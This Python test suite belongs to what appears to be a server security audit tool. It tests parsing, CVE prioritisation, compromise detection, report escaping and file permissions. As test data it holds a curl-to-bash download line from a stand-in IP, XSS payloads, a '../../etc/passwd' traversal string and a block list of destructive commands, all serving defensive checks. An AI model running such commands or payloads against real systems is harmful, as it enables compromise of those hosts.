import json
import os
import tempfile
import unittest
from datetime import date

from checksec import baseline as bl
from checksec import cli, cvss, demo, engine, exceptions, report, vulns
from checksec.collection import parse
from checksec.feeds import Feeds
from checksec.inventory import Package, osv_ecosystem, parse_os, parse_packages, query_name_version


def feeds(tmp, offline=False):
    return Feeds(os.path.join(tmp, "cache"), offline=offline, http=demo.fake_http)


def keys(result, category=None):
    return {f["key"] for f in result["findings"] if category in (None, f["category"]) and not f.get("accepted")}


class TestParsing(unittest.TestCase):
    def test_sections_and_completeness(self):
        col = parse(demo.current_collection())
        self.assertTrue(col.complete)
        self.assertEqual(col.hostname, "srv-demo-web01")
        self.assertIn("/etc/cron.d/sys-update", col.files("cron"))
        truncated = parse(demo.current_collection().replace("@@@END", ""))
        self.assertFalse(truncated.complete)

    def test_os_and_ecosystems(self):
        col = parse(demo.current_collection())
        self.assertEqual(osv_ecosystem(parse_os(col))[0], "Debian:12")
        for os_release, eco in [("ID=ubuntu\nVERSION_ID=\"24.04\"", "Ubuntu:24.04:LTS"),
                                ("ID=ubuntu\nVERSION_ID=\"23.10\"", "Ubuntu:23.10"),
                                ("ID=rocky\nVERSION_ID=\"9.4\"", "Rocky Linux:9")]:
            c = parse(f"@@@SECTION os_release\n{os_release}\n@@@END\n")
            self.assertEqual(osv_ecosystem(parse_os(c))[0], eco)

    def test_debian_queries_use_source_package_and_kernel_mapping(self):
        p = Package("deb", "libssl3", "3.0.11-1~deb12u2", "openssl", "3.0.11-1~deb12u2", "amd64")
        self.assertEqual(query_name_version(p), ("openssl", "3.0.11-1~deb12u2"))
        k = Package("deb", "linux-image-6.1.0-18-amd64", "6.1.76-1", "linux-signed-amd64", "6.1.76+1", "amd64")
        self.assertEqual(query_name_version(k), ("linux", "6.1.76-1"))
        u = Package("deb", "linux-image-aws", "6.8.0-1015.16", "linux-signed-aws", "6.8.0-1015.16", "amd64")
        self.assertEqual(query_name_version(u)[0], "linux-aws")

    def test_rpm_packages(self):
        col = parse("@@@SECTION packages\nrpm\topenssl-libs\t1:3.0.7-25.el9_3\topenssl-3.0.7-25.el9_3.src.rpm\t\tx86_64\n@@@END\n")
        p = parse_packages(col)[0]
        self.assertEqual(p.source, "openssl")
        self.assertEqual(query_name_version(p), ("openssl-libs", "1:3.0.7-25.el9_3"))


class TestIntegrity(unittest.TestCase):
    def test_benign_missing_and_modified_binary(self):
        from checksec import checks
        col = parse("@@@SECTION integrity\ntool=dpkg --verify\n"
                    "missing     /var/lib/apt/lists/partial\n"
                    "missing     /usr/share/doc/x/README.gz\n"
                    "??5??????   /usr/bin/pinky\n"
                    "??5?????? c /etc/nginx/nginx.conf\n@@@END\n")
        ks = {f.key for f in checks.check_integrity(col)}
        self.assertIn("compromise:integrity-binaries", ks)
        self.assertNotIn("drift:integrity-missing", ks)
        self.assertIn("info:conffiles-modified", ks)


class TestCvss(unittest.TestCase):
    def test_reference_scores(self):
        self.assertEqual(cvss.base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"), 9.8)
        self.assertEqual(cvss.base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"), 10.0)
        self.assertEqual(cvss.base_score("CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"), 7.8)
        self.assertEqual(cvss.base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"), 7.5)
        self.assertEqual(cvss.base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"), 6.1)
        self.assertIsNone(cvss.base_score("CVSS:4.0/AV:N/AC:L"))


class TestPriority(unittest.TestCase):
    def test_rules(self):
        self.assertEqual(vulns.prioritize(True, 0.0, 2.0, False)[0], "P1")
        self.assertEqual(vulns.prioritize(False, 0.01, 8.1, True)[0], "P1")
        self.assertEqual(vulns.prioritize(False, 0.35, 7.5, False)[0], "P2")
        self.assertEqual(vulns.prioritize(False, 0.0, 7.8, False)[0], "P3")
        self.assertEqual(vulns.prioritize(False, 0.0, 4.0, False)[0], "P4")


class TestScenario(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        base = parse(demo.baseline_collection())
        r = engine.run(base, feeds(self.tmp))
        self.bpath = os.path.join(self.tmp, "b.json")
        bl.save(self.bpath, base, r["_snapshot"])

    def test_clean_baseline_against_itself(self):
        r = engine.run(parse(demo.baseline_collection()), feeds(self.tmp), baseline_path=self.bpath)
        self.assertEqual(keys(r, "drift"), set())
        self.assertEqual(keys(r, "compromise"), set())
        self.assertEqual(r["verdict"], "orange")   # CVE applicables, mais aucun indicateur

    def test_compromised_server(self):
        r = engine.run(parse(demo.current_collection()), feeds(self.tmp), baseline_path=self.bpath)
        self.assertEqual(r["verdict"], "red")
        k = keys(r)
        for expected in ["compromise:integrity-binaries", "compromise:uid0:sysbackup",
                         "compromise:listener:/var/tmp/.font-unix/kworkerd",
                         "drift:ssh-keys-added", "drift:cron:/etc/cron.d/sys-update", "drift:listening",
                         "drift:sudoers:/etc/sudoers.d/90-backup", "drift:systemd-units",
                         "patch:kernel-not-running", "patch:stale-process:/usr/sbin/nginx",
                         "vuln:nginx:CVE-2099-0002", "vuln:linux:CVE-2099-0004"]:
            self.assertIn(expected, k)
        tmp_lib = [f for f in r["findings"] if f["key"].startswith("compromise:tmp-lib")]
        self.assertEqual(len(tmp_lib), 1)
        cron = next(f for f in r["findings"] if f["key"] == "drift:cron:/etc/cron.d/sys-update")
        self.assertEqual(cron["severity"], "critical")
        nginx = next(f for f in r["findings"] if f["key"] == "vuln:nginx:CVE-2099-0002")
        self.assertTrue(nginx["extra"]["kev"] and nginx["extra"]["exposed"])
        self.assertEqual(nginx["extra"]["priority"], "P1")
        ssh = next(f for f in r["findings"] if f["key"] == "vuln:openssh:CVE-2099-0003")
        self.assertEqual(ssh["extra"]["priority"], "P1")      # exposé + CVSS 8.1
        pg = [f for f in r["findings"] if f["category"] == "vuln" and f["extra"]["package"] == "postgresql-15"]
        self.assertEqual(pg, [])

    def test_offline_without_cache_never_claims_green(self):
        tmp2 = tempfile.mkdtemp()
        r = engine.run(parse(demo.baseline_collection()), feeds(tmp2, offline=True))
        self.assertIn("coverage:osv-unknown", keys(r))
        self.assertFalse(r["completeness"]["complete"])

    def test_green_requires_complete_coverage(self):
        from checksec.findings import Finding
        gap = Finding(key="coverage:osv-unknown", category="coverage", severity="high", title="CVE non vérifiées")
        info = Finding(key="info:x", category="coverage", severity="info", title="info")
        self.assertEqual(engine.verdict([info]), "green")
        self.assertEqual(engine.verdict([info, gap]), "incomplete")
        gap.accepted = {"type": "acceptation"}
        self.assertEqual(engine.verdict([info, gap]), "green")

    def test_baseline_refused_when_compromised(self):
        r = engine.run(parse(demo.current_collection()), feeds(self.tmp))
        self.assertTrue(engine.blocking_for_baseline(r))
        path = os.path.join(self.tmp, "cur.txt")
        with open(path, "w") as fh:
            fh.write(demo.current_collection())
        os.environ["CHECKSEC_CACHE"] = os.path.join(self.tmp, "cache")
        code = cli.main(["--cache-dir", os.path.join(self.tmp, "cache"), "--offline",
                         "--baseline-dir", os.path.join(self.tmp, "bl"), "baseline", path])
        self.assertEqual(code, 2)
        self.assertFalse(os.path.exists(os.path.join(self.tmp, "bl", "srv-demo-web01.json")))


class TestExceptions(unittest.TestCase):
    def _run(self, today, vex=None, acc=None):
        tmp = tempfile.mkdtemp()
        col = parse(demo.current_collection())
        r = engine.run(col, feeds(tmp))
        from checksec.findings import Finding
        fs = [Finding(**{k: v for k, v in f.items() if k not in ("severity_fr", "attack_names")})
              for f in r["findings"]]
        paths = []
        for doc in (vex, acc):
            if doc is None:
                paths.append(None)
                continue
            p = os.path.join(tmp, f"{len(paths)}.json")
            with open(p, "w") as fh:
                json.dump(doc, fh)
            paths.append(p)
        warn = exceptions.apply(fs, paths[0], paths[1], col.hostname, today=today)
        return fs, warn

    def test_vex_applies_then_expires(self):
        fs, _ = self._run(date(2099, 2, 20), vex=demo.VEX_DOC)
        curl = next(f for f in fs if f.key == "vuln:curl:CVE-2099-0006")
        self.assertEqual(curl.accepted["status"], "not_affected")
        fs, warn = self._run(date(2099, 7, 1), vex=demo.VEX_DOC)
        curl = next(f for f in fs if f.key == "vuln:curl:CVE-2099-0006")
        self.assertIsNone(curl.accepted)
        self.assertTrue(any("expirée" in w for w in warn))

    def test_acceptance_requires_justification(self):
        doc = {"accept": [{"key": "hardening:sshd:permitrootlogin", "by": "x"}]}
        fs, warn = self._run(date(2099, 2, 20), acc=doc)
        self.assertTrue(warn)
        self.assertTrue(all(f.accepted is None for f in fs if f.key == "hardening:sshd:permitrootlogin"))


class TestReportSafety(unittest.TestCase):
    def test_html_escapes_server_controlled_data(self):
        evil = demo.current_collection().replace(
            "hostname=srv-demo-web01", "hostname=<script>alert(1)</script>").replace(
            "curl -s http://203.0.113.50/u.sh | bash", "<img src=x onerror=alert(2)>")
        tmp = tempfile.mkdtemp()
        r = engine.run(parse(evil), feeds(tmp))
        html = report.render_html(r)
        self.assertNotIn("<script>alert", html)
        self.assertNotIn("<img src=x", html)
        self.assertIn("&lt;script&gt;", html)

    def test_output_filename_is_sanitized(self):
        self.assertEqual(cli._safe("../../etc/passwd"), ".._.._etc_passwd")


class TestPerimeter(unittest.TestCase):
    def setUp(self):
        from datetime import datetime, timezone
        from checksec import perimeter
        self.perimeter = perimeter
        self.tmp = tempfile.mkdtemp()
        r = engine.run(parse(demo.current_collection()), feeds(self.tmp))
        self.rep = os.path.join(self.tmp, "reports")
        os.makedirs(self.rep)
        with open(os.path.join(self.rep, "srv-demo-web01-1.json"), "w") as fh:
            fh.write(report.to_json(r))
        other = json.loads(report.to_json(r))
        other.update(host="srv-inconnu", verdict="green")
        with open(os.path.join(self.rep, "srv-inconnu-1.json"), "w") as fh:
            json.dump(other, fh)
        self.now = datetime(2099, 2, 21, tzinfo=timezone.utc)

    def _inv(self, text):
        path = os.path.join(self.tmp, "inv.csv")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(text)
        return self.perimeter.load_inventory(path)

    def test_inventory_both_separators(self):
        a = self._inv("# commentaire\nhote;adresse;zone\nweb;10.0.0.1;DMZ\n")
        b = self._inv("hote,adresse,zone\nweb,10.0.0.1,DMZ\n")
        self.assertEqual(a[0]["zone"], "DMZ")
        self.assertEqual(a, b)

    def test_statuses_and_matrices(self):
        inv = self._inv("hote;zone;criticite\nsrv-demo-web01;DMZ;critique\nsrv-db;interne;haute\n")
        p = self.perimeter.build(inv, self.perimeter.latest_reports(self.rep), now=self.now)
        st = {h["host"]: h["status"] for h in p["hosts"]}
        self.assertEqual(st, {"srv-demo-web01": "red", "srv-db": "never", "srv-inconnu": "unlisted"})
        self.assertEqual(p["kpi"]["coverage_pct"], 50)
        ports = {e["port"]: e for e in p["exposure"]}
        self.assertIn("4444", ports)
        self.assertNotIn("5432", ports)       # PostgreSQL n'écoute que sur localhost
        ids = {a["identity"] for a in p["access"]}
        self.assertIn("sysbackup", ids)

    def test_stale_audit(self):
        from datetime import datetime, timezone
        inv = self._inv("hote\nsrv-demo-web01\n")
        reps = self.perimeter.latest_reports(self.rep)
        reps["srv-demo-web01"]["verdict"] = "orange"
        p = self.perimeter.build(inv, reps, max_age_days=8, now=datetime(2099, 4, 1, tzinfo=timezone.utc))
        self.assertEqual(p["hosts"][0]["status"], "stale")

    def test_html_escaped(self):
        inv = self._inv("hote;proprietaire\nsrv-demo-web01;<script>x</script>\n")
        p = self.perimeter.build(inv, self.perimeter.latest_reports(self.rep), now=self.now)
        html = self.perimeter.to_html(p, self.tmp)
        self.assertNotIn("<script>x", html)


class TestSourcesAndPrivacy(unittest.TestCase):
    def test_each_cve_links_to_official_sources(self):
        r = engine.run(parse(demo.current_collection()), feeds(tempfile.mkdtemp()))
        nginx = next(f for f in r["findings"] if f["key"] == "vuln:nginx:CVE-2099-0002")
        urls = [l["url"] for l in nginx["extra"]["links"]]
        self.assertIn("https://osv.dev/vulnerability/DSA-9001-1", urls)
        self.assertIn("https://security-tracker.debian.org/tracker/CVE-2099-0002", urls)
        self.assertIn("https://nvd.nist.gov/vuln/detail/CVE-2099-0002", urls)
        self.assertTrue(any("cisa.gov" in u for u in urls))          # KEV
        self.assertEqual(nginx["extra"]["cvss_from"], "DSA-9001-1")
        pubs = {s["name"]: s["publisher"] for s in r["sources"]}
        self.assertIn("CISA", pubs["CISA KEV"])
        html = report.render_html(r)
        self.assertIn("security-tracker.debian.org", html)
        self.assertIn("Confidentialité", html)

    def test_outputs_are_private(self):
        import stat
        tmp = tempfile.mkdtemp()
        out = os.path.join(tmp, "reports")
        col = parse(demo.current_collection())
        r = engine.run(col, feeds(tmp))
        base = cli.write_outputs(r, col, out)
        self.assertEqual(stat.S_IMODE(os.stat(out).st_mode), 0o700)
        for ext in (".html", ".json", ".sbom.cdx.json", ".collect.txt"):
            self.assertEqual(stat.S_IMODE(os.stat(base + ext).st_mode), 0o600, ext)
        bpath = os.path.join(tmp, "bl", "x.json")
        bl.save(bpath, col, r["_snapshot"])
        self.assertEqual(stat.S_IMODE(os.stat(bpath).st_mode), 0o600)

    def test_lab_can_disable_restriction(self):
        import stat
        os.environ["CHECKSEC_PRIVATE"] = "0"
        try:
            from checksec import privacy
            path = os.path.join(tempfile.mkdtemp(), "f.txt")
            privacy.write_private(path, "x")
            self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o644)
        finally:
            del os.environ["CHECKSEC_PRIVATE"]


class TestCollectorScript(unittest.TestCase):
    def test_collector_is_read_only(self):
        path = os.path.join(os.path.dirname(os.path.dirname(__file__)), "collector", "audit-collect.sh")
        with open(path) as fh:
            src = "\n".join(l for l in fh.read().splitlines() if not l.strip().startswith("#"))
        import re
        # aucune redirection vers un fichier (seul /dev/null est permis)
        self.assertIsNone(re.search(r">>?\s*(?!/dev/null|&)[\w/$\"]", src.replace("2>&1", "")))
        for cmd in ["rm", "mv", "cp", "tee", "chmod", "chown", "touch", "mkdir", "dd", "truncate", "kill"]:
            self.assertIsNone(re.search(rf"(^|[\s;|&(]){cmd}\s", src), cmd)
        for forbidden in ["apt-get update", "apt update", "dnf makecache", "systemctl restart",
                          "systemctl stop", "apt-get install", "dnf install"]:
            self.assertNotIn(forbidden, src, forbidden)


if __name__ == "__main__":
    unittest.main()
